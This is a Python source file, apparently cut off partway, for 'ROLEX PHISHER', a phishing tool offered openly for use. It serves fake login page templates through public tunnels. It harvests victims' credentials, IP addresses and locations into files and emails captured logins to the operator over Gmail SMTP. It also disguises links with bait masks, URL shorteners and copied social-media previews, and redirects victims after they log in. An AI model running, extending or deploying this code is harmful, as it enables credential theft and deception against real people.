# -*- coding: UTF-8 -*-
# ToolName   : ROLEX PHISHER
# Author     : ROLEX
# License    : MIT
# Copyright  : ROLEX (2026)
# Based On   : S-Bait by SalmanK (MIT)
# Description: ROLEX PHISHER - matrix themed phishing tool

"""
MIT License

Copyright (c) 2026 ROLEX
Based on S-Bait, Copyright (c) 2026 SalmanK

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
"""

from argparse import ArgumentParser
from importlib import import_module as eximport
from hashlib import sha256
from json import dumps as stringify, loads as parse
from os import getenv, kill, listdir, makedirs, mkdir, mknod, popen, remove
from os.path import abspath, basename, dirname, isdir, isfile, join
from platform import uname
from re import search, sub
from shutil import copy2, get_terminal_size, rmtree
from signal import SIGINT
from subprocess import DEVNULL, PIPE, STDOUT, Popen, run
from smtplib import SMTP_SSL as smtp
from sys import stdout, version_info
from tarfile import open as taropen
from time import sleep
from zipfile import ZipFile

# ─── MATRIX COLORS ───
black="\033[0;30m"
red="\033[0;31m"
bred="\033[1;31m"
green="\033[0;32m"
bgreen="\033[1;32m"
yellow="\033[0;33m"
byellow="\033[1;33m"
blue="\033[0;34m"
bblue="\033[1;34m"
purple="\033[0;35m"
bpurple="\033[1;35m"
cyan="\033[0;36m"
bcyan="\033[1;36m"
white="\033[0;37m"
nc="\033[00m"

version="1.1.0"

ask  =     f"{green}[{white}?{green}] {yellow}"
success = f"{yellow}[{white}√{yellow}] {green}"
error  =    f"{blue}[{white}!{blue}] {red}"
info  =   f"{yellow}[{white}+{yellow}] {cyan}"
info2  =   f"{green}[{white}•{green}] {purple}"

logofooter = "\x52\x4f\x4c\x45\x58"
logo = rf"""
{green}██████╗  ██████╗ ██╗     ███████╗██╗  ██╗
{green}██╔══██╗██╔═══██╗██║     ██╔════╝╚██╗██╔╝
{green}██████╔╝██║   ██║██║     █████╗   ╚███╔╝ 
{green}██╔══██╗██║   ██║██║     ██╔══╝   ██╔██╗ 
{green}██║  ██║╚██████╔╝███████╗███████╗██╔╝ ██╗
{green}╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚══════╝╚═╝  ╚═╝
{yellow}{" "*24}[{blue}v{version}{yellow}]
{cyan}{" "*24}[{blue}By {green}{logofooter}{cyan}]
"""

lx_help = f"""
{info}Steps: {nc}
{blue}[1]{yellow} Go to {green}https://localxpose.io
{blue}[2]{yellow} Create an account 
{blue}[3]{yellow} Login to your account
{blue}[4]{yellow} Visit {green}https://localxpose.io/dashboard/access{yellow} and copy your authtoken
"""

slim_help = f"""
Logging into slim allows the generation of slim url. You just have to use a google account to login
"""

shadow_help="""
Shadow url is the url from which website previews are copied.
When sending url through social media like facebook/telegram, 
the previews are shown just below the url
"""

redir_help="""
Redirection url is the url which is used to redirect victim after successful login
"""

curl_help="""
Just a shortened url with your own masking
"""

zip_help="""
Add more templates from a zip file which will be downloaded from input url
"""

packages = [ "git", "php", "ssh" ]
modules = [ "requests", "rich", "beautifulsoup4:bs4" ]
tunnelers = [ "cloudflared", "loclx" ]
processes = [ "php", "ssh", "cloudflared", "loclx", "localxpose", ]
extensions = [ "png", "gif", "webm", "mkv", "mp4", "mp3", "wav", "ogg" ]

try:
    test = popen("cd $HOME && pwd").read()
except:
    exit()

supported_version = 3

if version_info[0] != supported_version:
    print(f"{error}Only Python version {supported_version} is supported!\nYour python version is {version_info[0]}")
    exit(0)

# ─── AUTO INSTALL PYTHON MODULES ───
for module in modules:
    if ":" in module:
        module, importer = module.split(":")
    else:
        importer = module
    try:
        eximport(importer)
    except ImportError:
        try:
            print(f"{info}Installing {module}...{nc}")
            run(f"pip3 install {module} --break-system-packages", shell=True)
        except:
            print(f"{error}{module} cannot be installed! Install it manually by {green}'pip3 install {module}'")
            exit(1)
    except:
        exit(1)

for module in modules:
    if ":" in module:
        module, importer = module.split(":")
    else:
        importer = module
    try:
        eximport(importer)
    except:
        print(f"{error}{module} cannot be installed! Install it manually by {green}'pip3 install {module}'")
        exit(1)

from requests import get, post, head, Session
from bs4 import BeautifulSoup
from requests.exceptions import ConnectionError
from rich.console import Console
from rich.panel import Panel
from rich.progress import BarColumn, Progress, TextColumn, TimeRemainingColumn, TransferSpeedColumn
from rich.traceback import install as override_default_traceback

override_default_traceback()
cprint = Console().print

columns = get_terminal_size().columns

# ─── ROLEX BRANDING ───
repo_url = "https://github.com/tfroelx-web/rolex-phisher"
sites_repo = "https://gitlab.com/meetsalmvn/baitsites"
websites_url = f"{sites_repo}/archive/main.zip"
repo_branch = "maxfiles-main"
CHANNEL_LINK = "https://t.me/+ZpSmug5tcTE2ZjBl"

home = getenv("HOME")
ssh_dir = f"{home}/.ssh"
sites_dir = f"{home}/.baitsites"
templates_file = f"{sites_dir}/templates.json"
tunneler_dir = f"{home}/.tunneler"
php_file = f"{tunneler_dir}/php.log"
cf_file = f"{tunneler_dir}/cf.log"
lx_file = f"{tunneler_dir}/loclx.log"
lhr_file = f"{tunneler_dir}/lhr.log"
svo_file = f"{tunneler_dir}/svo.log"
slim_file = f"{tunneler_dir}/slim.log"
site_dir = f"{home}/.site"
cred_file = f"{site_dir}/usernames.txt"
ip_file = f"{site_dir}/ip.txt"
info_file = f"{site_dir}/info.txt"
location_file = f"{site_dir}/location.txt"
log_file = f"{site_dir}/log.txt"
main_ip = "ip.txt"
main_info = "info.txt"
main_cred = "creds.txt"
main_location = "location.txt"
cred_json = "creds.json"
info_json = "info.json"
location_json = "location.json"
email_file = "files/email.json"
error_file = "error.log"
is_mail_ok = False
redir_url = ""
email = ""
password = ""
receiver = ""
cf_command = f"{tunneler_dir}/cloudflared"
lx_command = f"{tunneler_dir}/loclx"
slim_command = f"{tunneler_dir}/slim"
if isdir("/data/data/com.termux/files/home"):
    termux = True
    termux_extra_args = "SSL_CERT_FILE=/data/data/com.termux/files/usr/etc/tls/cert.pem termux-chroot"
    cf_command = f"{termux_extra_args} {cf_command}"
    lx_command = f"{termux_extra_args} {lx_command}"
    slim_command = f"{termux_extra_args} {slim_command}"
    saved_file = "/sdcard/.creds.txt"
else:
    termux = False
    saved_file = f"{home}/.creds.txt"

default_port = 8080
default_tunneler = "Cloudflared"
default_fest = "Birthday"
default_ytid = "6hHmkInZkMQ"
default_duration = 5000
default_type = "2"
default_template = "1"

if termux:
    default_dir = "/sdcard/Media"
else:
    default_dir = f"{home}/Media"

argparser = ArgumentParser()
argparser.add_argument("-p", "--port", type=int, default=default_port, help=f"ROLEX PHISHER server port [Default : {default_port}]")
argparser.add_argument("-t", "--type", help="ROLEX PHISHER phishing type index [Default : null]")
argparser.add_argument("-o", "--option", help="ROLEX PHISHER template index [ Default : null ]")
argparser.add_argument("-T", "--tunneler", default=default_tunneler, help=f"Tunneler [Default : {default_tunneler}]")
argparser.add_argument("-r", "--region", help="Region for loclx [Default: auto]")
argparser.add_argument("-S", "--subdomain", help="Subdomain for loclx [Pro Account] (Default: null)")
argparser.add_argument("-d", "--directory", default=default_dir, help=f"Media directory [Default : {default_dir}]")
argparser.add_argument("-f", "--fest", default=default_fest, help=f"Festival name [Default: {default_fest}]")
argparser.add_argument("-i", "--ytid", default=default_ytid, help=f"YouTube video ID [Default : {default_ytid}]")
argparser.add_argument("-u", "--url", help="Redirection url [Default : null]")
argparser.add_argument("-s", "--duration", type=int, default=default_duration, help=f"Media duration [Default : {default_duration}(ms)]")
argparser.add_argument("-m", "--mode", help="Mode [Default: normal]")
argparser.add_argument("-e", "--troubleshoot", help="Troubleshoot a tunneler [Default: null]")
argparser.add_argument("--nokey", help="Use localtunnel without ssh key", action="store_false")
argparser.add_argument("--kshrt", help="Show kshrt url", action="store_true")
argparser.add_argument("--noupdate", help="Skip update checking", action="store_false")
argparser.add_argument("--nokill", help="Skip killing services", action="store_false")

args = argparser.parse_args()

port = args.port
ptype = args.type
option = args.option
region = args.region
subdomain = args.subdomain
tunneler = args.tunneler
fest = args.fest
ytid = args.ytid
url = args.url
directory = args.directory
duration = args.duration
mode = args.mode
troubleshoot = args.troubleshoot
key = args.nokey if mode != "test" else False
update = args.noupdate
kill = args.noupdate
kshrt = args.kshrt

local_url = f"127.0.0.1:{port}"

ts_commands = {
    "cloudflared": f"{cf_command} tunnel -url {local_url}",
    "localxpose": f"{lx_command} tunnel http -t {local_url}",
    "localhostrun": f"ssh -R 80:{local_url} localhost.run -T -n",
    "serveo": f"ssh -R 80:{local_url} serveo.net -T -n",
    "slim": f"{slim_command} share --port {port}",
    "cf": f"{cf_command} tunnel -url {local_url}",
    "loclx": f"{lx_command} tunnel http -t {local_url}",
    "lhr": f"ssh -R 80:{local_url} localhost.run -T -n",
    "svo": f"ssh -R 80:{local_url} serveo.net -T -n"
}

# ─── MATRIX RAIN EFFECT ───
def matrix_rain(duration=2.5):
    """Green matrix chars fall for given seconds, then clear."""
    import random
    from time import time as _time
    chars = "01アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン"
    w = get_terminal_size().columns
    h = 20
    drops = [random.randint(0, h) for _ in range(w)]
    end = _time() + duration
    stdout.write("\033[?25l")
    while _time() < end:
        stdout.write("\033[H")
        for y in range(h):
            line = []
            for x in range(w):
                if drops[x] == y:
                    line.append(f"{bgreen}{random.choice(chars)}{nc}")
                elif drops[x] - 1 == y or drops[x] - 2 == y:
                    line.append(f"{green}{random.choice(chars)}{nc}")
                else:
                    line.append(" ")
            stdout.write("".join(line) + "\n")
        for x in range(w):
            if drops[x] >= h:
                drops[x] = 0
            else:
                drops[x] += 1
        stdout.flush()
        sleep(0.05)
    stdout.write("\033[?25h")
    stdout.write("\033[H\033[J")

# ─── utility functions ───
def is_installed(package):
    return bgtask(f"command -v {package}").wait() == 0

def is_running(process):
    exit_code = bgtask(f"pidof {process}").wait()
    return exit_code == 0

def is_json(myjson):
    try:
        parse(myjson)
        return True
    except:
        return False

def copy(path1, path2):
    if isdir(path1):
        for item in listdir(path1):
            old_file = join(path1, item)
            new_file = join(path2, item)
            if isdir(old_file):
                copy(old_file, new_file)
            else:
                makedirs(dirname(new_file), exist_ok=True)
                copy2(old_file, new_file)
    if isfile(path1):
        if isdir(path2):
            copy2(path1, path2)

def delete(*paths, recreate=False):
    for path in paths:
        if isdir(path):
            if recreate:
                rmtree(path)
                mkdir(path)
            else:
                rmtree(path)
        if isfile(path):
            remove(path)

def cat(file):
    if isfile(file):
        with open(file, "r") as filedata:
            return filedata.read()
    return ""

def sed(text1, text2, filename1, filename2=None, occurences=None):
    filedata1 = cat(filename1)
    if filename2 is None:
        filename2 = filename1
    if occurences is None:
        filedata2 = filedata1.replace(text1, text2)
    else:
        filedata2 = filedata1.replace(text1, text2, occurences)
    write(filedata2, filename2)

def grep(regex, target):
    if isfile(target):
        content = cat(target)
    else:
        content = target
    results = search(regex, content)
    if results is not None:
        return results.group(1)
    return ""

def write(text, filename):
    with open(filename, "w") as file:
        file.write(str(text)+"\n")

def append(text, filename):
    with open(filename, "a") as file:
        file.write(str(text)+"\n")

def get_ver(ver):
    return int(ver.replace(".", "", 2))

def sprint(text, second=0.05):
    for line in text + '\n':
        stdout.write(line)
        stdout.flush()
        sleep(second)

def lolcat(text):
    if is_installed("lolcat"):
        run(["lolcat"], input=text, text=True)
    else:
        print(text)

def show_file_data(file):
    lines = cat(file).splitlines()
    text = ""
    for line in lines:
        text += f"[cyan][[/][green]*[/][cyan]][/][yellow] {line}[/]\n"
    cprint(Panel(text.strip(), title="[bold green]ROLEX PHISHER[/][cyan] Data[/]", title_align="left", border_style="green"))

def text2json(text):
    json = {}
    lines = text.splitlines()
    for line in lines:
        if ":" in line:
            key = line.split(":")[0]
            value = line.split(":")[1]
            for _ in line:
                json[key.strip()] = value.strip()
    return json

def add_json(json, filename):
    content = cat(filename)
    if is_json(content) or content == "":
        new_content = [] if content == "" else parse(content)
        if isinstance(new_content, list):
            new_content.append(json)
            string = stringify(new_content, indent=2)
            write(string, filename)

def shell(command, capture_output=False):
    try:
        return run(command, shell=True, text=True, stderr=STDOUT if capture_output else None, stdout=PIPE if capture_output else None)
    except Exception as e:
        append(e, error_file)

def bgtask(command, stdout=PIPE, stderr=DEVNULL, cwd="./"):
    try:
        return Popen(command, shell=True, stdout=stdout, stderr=stderr, cwd=cwd)
    except Exception as e:
        append(e, error_file)

def get_meta(url):
    headers = {
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.5005.99 Safari/537.36",
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
        "accept-language": "en-GB,en-US;q=0.9,en;q=0.8"
    }
    if "facebook" in url:
        headers.update({
            "upgrade-insecure-requests": "1",
            "dnt": "1",
            "content-type": "application/x-www-form-url-encoded",
            "origin": "https://m.facebook.com",
            "referer": "https://m.facebook.com/",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-user": "empty",
            "sec-fetch-dest": "document",
            "sec-ch-ua-platform": "Android",
            "accept-encoding": "gzip, deflate br"
        })
    allmeta = ""
    try:
        response = get(url, headers=headers).text
        soup = BeautifulSoup(response, "html.parser")
        metas = soup.find_all("meta")
        if metas:
            allmeta = "\n".join([str(meta) for meta in metas])
    except Exception as e:
        append(e, error_file)
    return allmeta

def exception_handler(e):
    lines_arr = []
    tb = e.__traceback__
    while tb is not None:
        if tb.tb_frame.f_code.co_filename == abspath(__file__):
            lines_arr.append(str(tb.tb_lineno))
        tb = tb.tb_next
    name = type(e).__name__
    append(e, error_file)
    message = str(e).split(":")[0] if ":" in str(e) else (str(e).split("(")[0] if "(" in str(e) else str(e))
    lines_no = ", ".join(lines_arr) if lines_arr else "?"
    print(f"{error}{name}: {message} at lines {lines_no}")

# ─── FIXED INTERNET CHECK (FINITE RETRIES, NO INFINITE LOOP) ───
def internet(url="https://api.github.com", timeout=5, max_retries=3):
    """Check internet. Returns True if connected, False if failed after retries."""
    for attempt in range(max_retries):
        try:
            head(url=url, timeout=timeout)
            return True
        except ConnectionError:
            if attempt < max_retries - 1:
                print(f"\n{error}No internet! Retrying {attempt+1}/{max_retries}...{nc}")
                sleep(2)
            else:
                print(f"\n{error}No internet after {max_retries} attempts!{nc}")
                return False
        except Exception as e:
            if attempt < max_retries - 1:
                print(f"{error}{str(e)} — retrying...{nc}")
                sleep(2)
            else:
                print(f"{error}{str(e)}{nc}")
                return False
    return False

# ─── AUTO INSTALL PACKAGES ───
def auto_install_packages():
    """Install missing packages (git, php, ssh, python-pip) automatically."""
    global termux
    for pkg_name, check_cmd in [
        ("git", "git"),
        ("php", "php"),
        ("openssh", "ssh"),
    ]:
        if not is_installed(check_cmd):
            sprint(f"\n{info}Installing {pkg_name}...{nc}")
            if termux:
                shell(f"pkg install {pkg_name} -y")
            elif is_installed("apt"):
                shell(f"sudo apt install -y {pkg_name}")
            elif is_installed("apt-get"):
                shell(f"sudo apt-get install -y {pkg_name}")
            elif is_installed("pacman"):
                shell(f"sudo pacman -S {pkg_name} --noconfirm")
            elif is_installed("yum"):
                shell(f"sudo yum install -y {pkg_name}")
            elif is_installed("dnf"):
                shell(f"sudo dnf install -y {pkg_name}")
            elif is_installed("apk"):
                shell(f"apk add {pkg_name}")
            elif is_installed("brew"):
                shell(f"brew install {pkg_name}")
    if not is_installed("pip3"):
        sprint(f"\n{info}Installing python-pip...{nc}")
        if termux:
            shell("pkg install python-pip -y")
        elif is_installed("apt"):
            shell("sudo apt install -y python3-pip")
    for module in modules:
        if ":" in module:
            module, importer = module.split(":")
        else:
            importer = module
        try:
            eximport(importer)
        except ImportError:
            sprint(f"\n{info}Installing {module}...{nc}")
            shell(f"pip3 install {module} --break-system-packages")
            try:
                eximport(importer)
            except:
                print(f"{error}{module} install failed! Run manually: pip3 install {module}{nc}")
                return False
    return True

# ─── CONTINUE: UI, menus, server, waiter ───

def show_options(sites, is_main=True, is_login=False):
    total_sites = len(sites)
    def optioner(index, text, max_len):
        if text == "":
            return ""
        space = " " * (max_len - len(text))
        if isinstance(index, (int, float)):
            new_index = str(index+1) if index >= 9 else "0"+str(index+1)
        else:
            new_index = index
        return f"{green}[{white}{new_index}{green}] {yellow}{text}{space}"
    first_index = 0
    one_third = int(total_sites/3)
    if total_sites % 3 > 0:
        one_third += 1
    options = "\n\n"
    first_column = 23
    second_column = 17
    total_duo_column = first_column + second_column
    while first_index < one_third and total_sites > 10:
        second_index = first_index + one_third
        third_index = second_index + one_third
        options += optioner(first_index, sites[first_index], first_column)
        options += optioner(second_index, sites[second_index], second_column)
        options += optioner(third_index, sites[third_index] if third_index < total_sites else "", 1)
        options += "\n"
        first_index += 1
    if total_sites < 10:
        for i in range(total_sites):
            options += optioner(i, sites[i], 20) + "\n"
    pre_col = 12
    next_col = int((total_duo_column - pre_col) / 2)
    options += "\n"
    if is_main:
        options += optioner("o", "AddZip", pre_col)
        options += optioner("m", "More Tools", next_col)
        options += optioner("u", "Update Sites", next_col)
        options += "\n"
        options += optioner("a", "About", next_col * 2 + 2)
        options += optioner("0", "Exit", 1)
    else:
        options += optioner("a", "About", pre_col)
        if is_login and cat(saved_file) != "":
            options += optioner("x", "Main Menu", next_col - 1)
            options += optioner("s", "Saved", next_col - 1)
        else:
            options += " " * (first_column - pre_col + 1)
            options += optioner("x", "Main Menu", second_column + 1)
        options += optioner("0", "Exit", 1)
    options += "\n"
    lolcat(options)

def clear(fast=False, lol=False):
    shell("clear")
    if fast:
        print(logo)
    elif lol:
        lolcat(logo)
    else:
        sprint(logo, 0.01)

def installer(package, package_name=None):
    if package_name is None:
        package_name = package
    for pacman in ["pkg", "apt", "apt-get", "apk", "yum", "dnf", "brew", "pacman"]:
        if is_installed(pacman):
            if not is_installed(package):
                sprint(f"\n{info}Installing {package}{nc}")
                if pacman == "pacman":
                    shell(f"sudo {pacman} -S {package_name} --noconfirm")
                elif pacman == "apk":
                    if is_installed("sudo"):
                        shell(f"sudo {pacman} add {package_name}")
                    else:
                        shell(f"{pacman} add -y {package_name}")
                elif is_installed("sudo"):
                    shell(f"sudo {pacman} install -y {package_name}")
                else:
                    shell(f"{pacman} install -y {package_name}")
                break
    if is_installed("brew"):
        if not is_installed("cloudflare"):
            shell("brew install cloudflare/cloudflare/cloudflared")
        if not is_installed("localxpose"):
            shell("brew install localxpose")

def killer():
    for process in processes:
        if kill and is_running(process):
            output = shell(f"pidof {process}", True).stdout.strip()
            if " " in output:
                for pid in output.split(" "):
                    kill(int(pid), SIGINT)
            elif output != "":
                kill(int(output), SIGINT)
            else:
                print()

def send_mail(msg):
    global email, password, receiver
    message = f"From: {email}\nTo: {receiver}\nSubject: ROLEX PHISHER Login Credentials\n\n{msg}"
    try:
        if internet():
            with smtp('smtp.gmail.com', 465) as server:
                server.login(email, password)
                server.sendmail(email, receiver, message)
    except Exception as e:
        append(e, error_file)
        print(f"{error}{str(e)}")

def readable(byte, precision=2, is_speed=False):
    for unit in ["Bt", "KB", "MB", "GB"]:
        floatbyte = round(byte, precision)
        space = ' ' * (6 - len(str(floatbyte)))
        if byte < 1024.0:
            size = f"{floatbyte} {unit}/s{space}" if is_speed else f"{floatbyte} {unit}{space}"
            break
        byte /= 1024.0
    return size

def download(url, path):
    session = Session()
    filename = basename(path)
    directory = dirname(path)
    retry = 3
    if directory != "" and not isdir(directory):
        mkdir(directory)
    newfile = filename.split(".")[0] if "." in filename else filename
    for i in range(retry):
        try:
            print()
            with open(path, "wb") as file:
                response = session.get(url, stream=True, timeout=20)
                total_length = response.headers.get('content-length')
                if total_length is None:
                    file.write(response.content)
                else:
                    total_length = int(total_length)
                    with Progress(
                        TextColumn("[bold blue]{task.fields[filename]}", justify="right"),
                        BarColumn(bar_width=None),
                        "[progress.percentage]{task.percentage:>3.1f}%",
                        "•", TransferSpeedColumn(), "•", TimeRemainingColumn()
                    ) as progress:
                        task = progress.add_task(newfile, total=total_length, filename=newfile.title())
                        for data in response.iter_content(chunk_size=4096):
                            file.write(data)
                            progress.update(task, advance=len(data))
                break
        except Exception as e:
            remove(path)
            append(e, error_file)
            print(f"\n{error}Download failed due to: {str(e)}")
            print(f"\n{info}Retrying {i}/{retry}{nc}")
            sleep(1)
    if not isfile(path):
        print(f"\n{error}Download failed permanently!")
        pexit()

def extract(filename, extract_path='.', pwd=None):
    directory = dirname(extract_path)
    newfile = filename.split(".")[0] if "." in filename else filename
    if directory != "" and not isdir(directory):
        mkdir(directory)
    print(f"\n{info}Extracting {green}{newfile.title()}{nc}...\n")
    try:
        if ".zip" in filename:
            with ZipFile(filename, 'r') as zip_ref:
                if pwd is None:
                    zip_ref.extractall(extract_path)
                else:
                    try:
                        zip_ref.extractall(extract_path, pwd=bytes(pwd, "utf-8"))
                    except:
                        print(f"\n{error}Wrong password!")
                        delete(filename)
                        exit()
            return
        tar = taropen(filename, 'r')
        for item in tar:
            tar.extract(item, extract_path)
            if ".tgz" in item.name or ".tar" in item.name:
                extract(item.name, "./" + item.name[:item.name.rfind('/')])
    except Exception as e:
        append(e, error_file)
        delete(filename)
        print(f"{error}{str(e)}")
        exit(1)

def get_media():
    extension_filter = lambda filename: filename.split('.')[-1] in extensions
    media_files = []
    for filename in filter(extension_filter, listdir(site_dir)):
        if filename not in ["desc.png", "kk.jpg"]:
            media_files.append(f"{site_dir}/{filename}")
    return media_files

def write_meta(url):
    while True:
        if url is None or url == "":
            metaurl = input(f"\n{ask}{bcyan}Enter shadow url {green}({blue}for social media preview{green}){bcyan}[{red}press enter to skip{bcyan}] : {green}")
        else:
            metaurl = url
        if metaurl == "":
            break
        elif metaurl == "help":
            sprint(shadow_help)
        else:
            allmeta = get_meta(metaurl)
            if allmeta == "":
                print(f"\n{error}No preview generated from specified URL!")
            write(allmeta, f"{site_dir}/meta.php")
            break

def write_redirect():
    global url, redir_url
    while True:
        if url is None or url == "":
            redirect_url = input(f"\n{ask}{bcyan}Enter redirection url{bcyan}[{red}press enter to skip{bcyan}] : {green}")
        else:
            redirect_url = url
        if redirect_url is None or redirect_url == "":
            redirect_url = redir_url
            sed("redirectUrl", redirect_url, f"{site_dir}/login.php")
            break
        else:
            sed("redirectUrl", redirect_url, f"{site_dir}/login.php")
            break
        if redirect_url == "help":
            sprint(redir_help)

def update_sites():
    shell(f"git -C {sites_dir} update-index --assume-unchanged templates.json")
    shell(f"git -C {sites_dir} pull origin main")

def pexit():
    killer()
    sprint(f"\n{info2}Thanks for using ROLEX PHISHER!\n{nc}")
    exit(0)

def lx_token():
    global lx_command
    while True:
        status = shell(f"{lx_command} account status", True).stdout.strip().lower()
        if "error" not in status:
            break
        has_token = input(f"\n{ask}Do you have loclx access token? [y/N/help]: {green}")
        if has_token == "y":
            shell(f"{lx_command} account login")
            break
        elif has_token == "help":
            sprint(lx_help, 0.01)
            sleep(3)
        elif has_token in ["n", ""]:
            break
        else:
            print(f"\n{error}Invalid input '{has_token}'!")
            sleep(1)

def ssh_key():
    if key and not isfile(f"{ssh_dir}/id_rsa"):
        is_no_pass = bgtask(f"ssh-keygen -y -P '' -f {ssh_dir}/id_rsa").wait()
        if is_no_pass != 0:
            pass
        print(nc)
        shell(f"mkdir -p {ssh_dir} && ssh-keygen -N '' -t rsa -f {ssh_dir}/id_rsa")
    is_known = bgtask("ssh-keygen -F localhost.run").wait()
    if is_known != 0:
        shell(f"ssh-keyscan -H localhost.run >> {ssh_dir}/known_hosts", True)
    is_known2 = bgtask("ssh-keygen -F serveo.net").wait()
    if is_known2 != 0:
        shell(f"ssh-keyscan -H serveo.net >> {ssh_dir}/known_hosts", True)

def slim_setup():
    global slim_command
    try:
        status = shell(f"{slim_command} domain list", True).stdout.strip().lower()
        if "not logged in" in status:
            is_slim = input(f"\n{ask}Want to login in slim to get slim urls?[y/N/help] > {green}").lower()
            if is_slim == "y":
                status = shell(f"{slim_command} login", True).stdout.strip().lower()
                if "logged in" in status:
                    sprint(f"\n{success}Logged into slim successfully!")
                else:
                    sprint(f"\n{error}Failed to log in")
                    append(status, error_file)
            elif is_slim == "help":
                sprint(slim_help, 0.01)
                sleep(3)
    except Exception as e:
        append(e, error_file)

def set_login():
    write_meta(None)
    write_redirect()

def set_image():
    global fest, ytid
    sed("festName", fest, f"{site_dir}/index.html.php")
    ytid = sub("([/%+&?={} ])", "", ytid)
    sed("ytId", ytid, f"{site_dir}/index.html.php")

def set_duration():
    global duration
    recordingTime = str(duration)
    sed("recordingTime", recordingTime, f"{site_dir}/recorder.js")

def set_redirect(redir_url, write=False):
    global mask, url
    if redir_url != "":
        if url is not None:
            website = url
        else:
            website = input(f"\n{ask}Enter the url to redirect {cyan}[{purple}press enter to use default{cyan}]{blue}> {green}")
        if website == "":
            website = redir_url
        if write:
            write_meta(website)
        if mask == "":
            mask = f'https://{sub("([/%+&?={} ])", "-", sub("https?://", "", website))}'
        sed("redirectUrl", website, f"{site_dir}/index.php")

def add_zip():
    while True:
        zip_url = input(f"\n{ask}Enter the download url of zipfile: ")
        if zip_url is None or zip_url == "":
            sprint("{error}No URL specified")
            break
        elif zip_url == "help":
            sprint(zip_help)
        else:
            download(zip_url, "sites.zip")
            pwd = input(f"\n{ask}Enter the password of zipfile: ")
            extract("sites.zip", sites_dir, pwd)
            remove("sites.zip")
            break

def url_manager(url, tunneler):
    global mask
    masked = mask + "@" + url.replace('https://', '')
    title = f"[bold green]{tunneler}[/]"
    text = f"[green]URL[/] [white]:[/] [yellow]{url}[/]\n[green]MaskedURL[/] [white]:[/] [yellow]{masked}[/]"
    cprint(Panel(text, title=title, title_align="left", border_style="green"))
    sleep(0.5)

def kshrten(url):
    route_map = {
        ".trycloudflare.com": "cf",
        ".loclx.io": "lx",
        ".lhr.life": "lhr",
        ".lhr.pro": "lhro",
        ".serveo.net": "svo",
        ".slim.show": "slim",
    }
    route = link = ""
    for key in route_map.keys():
        if key in url:
            route = route_map[key]
            link = url.replace("https://", "").replace(key, "")
    website = f"https://krshrt.onrender.com/{route}/{link}"
    if internet():
        try:
            res = post(website, timeout=30).text
        except Exception as e:
            append(e, error_file)
            res = ""
    else:
        res = ""
    shortened = res.split("\n")[0] if "\n" in res else res
    return shortened if "https://" in shortened else ""

def shortener1(url):
    website = "https://is.gd/create.php?format=simple&url=" + url.strip()
    if internet():
        try:
            res = get(website).text
        except Exception as e:
            append(e, error_file)
            res = ""
    else:
        res = ""
    shortened = res.split("\n")[0] if "\n" in res else res
    return shortened if "https://" in shortened else ""

def shortener2(url):
    website = "https://api.shrtco.de/v2/shorten?url=" + url.strip()
    if internet():
        try:
            res = get(website).text
            json_resp = parse(res)
        except Exception as e:
            append(e, error_file)
            json_resp = ""
    else:
        json_resp = ""
    if json_resp != "" and json_resp.get("ok"):
        return json_resp["result"]["full_short_link"]
    return ""

def shortener3(url):
    website = "https://tinyurl.com/api-create.php?url=" + url.strip()
    if internet():
        try:
            res = get(website).text
        except Exception as e:
            append(e, error_file)
            res = ""
    else:
        res = ""
    shortened = res.split("\n")[0] if "\n" in res else res
    return shortened if ("http://" in shortened or "https://" in shortened) else ""

def customfol():
    global mask
    while True:
        has_files = input(f"\n{ask}Do you have custom site files?[y/N/b] > {green}")
        if has_files == "y":
            fol = input(f"\n{ask}Enter the directory > {green}")
            if isdir(fol):
                if isfile(f"{fol}/index.php") or isfile(f"{fol}/index.html"):
                    inputmask = input(f"\n{ask}Enter a bait sentence (Example: free-money) > {green}")
                    mask = "https://" + sub("([/%+&?={} ])", "-", inputmask)
                    delete(f"{fol}/ip.txt", f"{fol}/usernames.txt")
                    copy(fol, site_dir)
                    return fol
                else:
                    sprint(f"\n{error}index.php/index.html is required but not found!")
            else:
                sprint(f"\n{error}Directory doesn't exist!")
        elif has_files == "b":
            main_menu()
        else:
            sprint(f"\n{info}Contact ROLEX")
            pexit()

def saved():
    clear()
    print(f"\n{info}Saved details: \n{nc}")
    show_file_data(saved_file)
    print(f"\n{green}[{white}0{green}]{yellow} Exit                     {green}[{white}x{green}]{yellow} Main Menu       \n")
    inp = input(f"\n{ask}Choose your option: {green}")
    if inp == "0":
        pexit()
    else:
        return

def about():
    clear()
    print(f"{green}[{white}ToolName{green}]      {cyan} : {yellow}[{green}ROLEX PHISHER{yellow}] ")
    print(f"{green}[{white}Version{green}]       {cyan} : {yellow}[{green}{version}{yellow}] ")
    print(f"{green}[{white}Author{green}]        {cyan} : {yellow}[{green}ROLEX{yellow}] ")
    print(f"{green}[{white}BasedOn{green}]       {cyan} : {yellow}[{green}S-Bait by SalmanK (MIT){yellow}] ")
    print(f"{green}[{white}Github{green}]        {cyan} : {yellow}[{green}https://github.com/tfroelx-web/rolex-phisher{yellow}] ")
    print(f"{green}[{white}Telegram{green}]      {cyan} : {yellow}[{green}https://t.me/+ZpSmug5tcTE2ZjBl{yellow}] ")
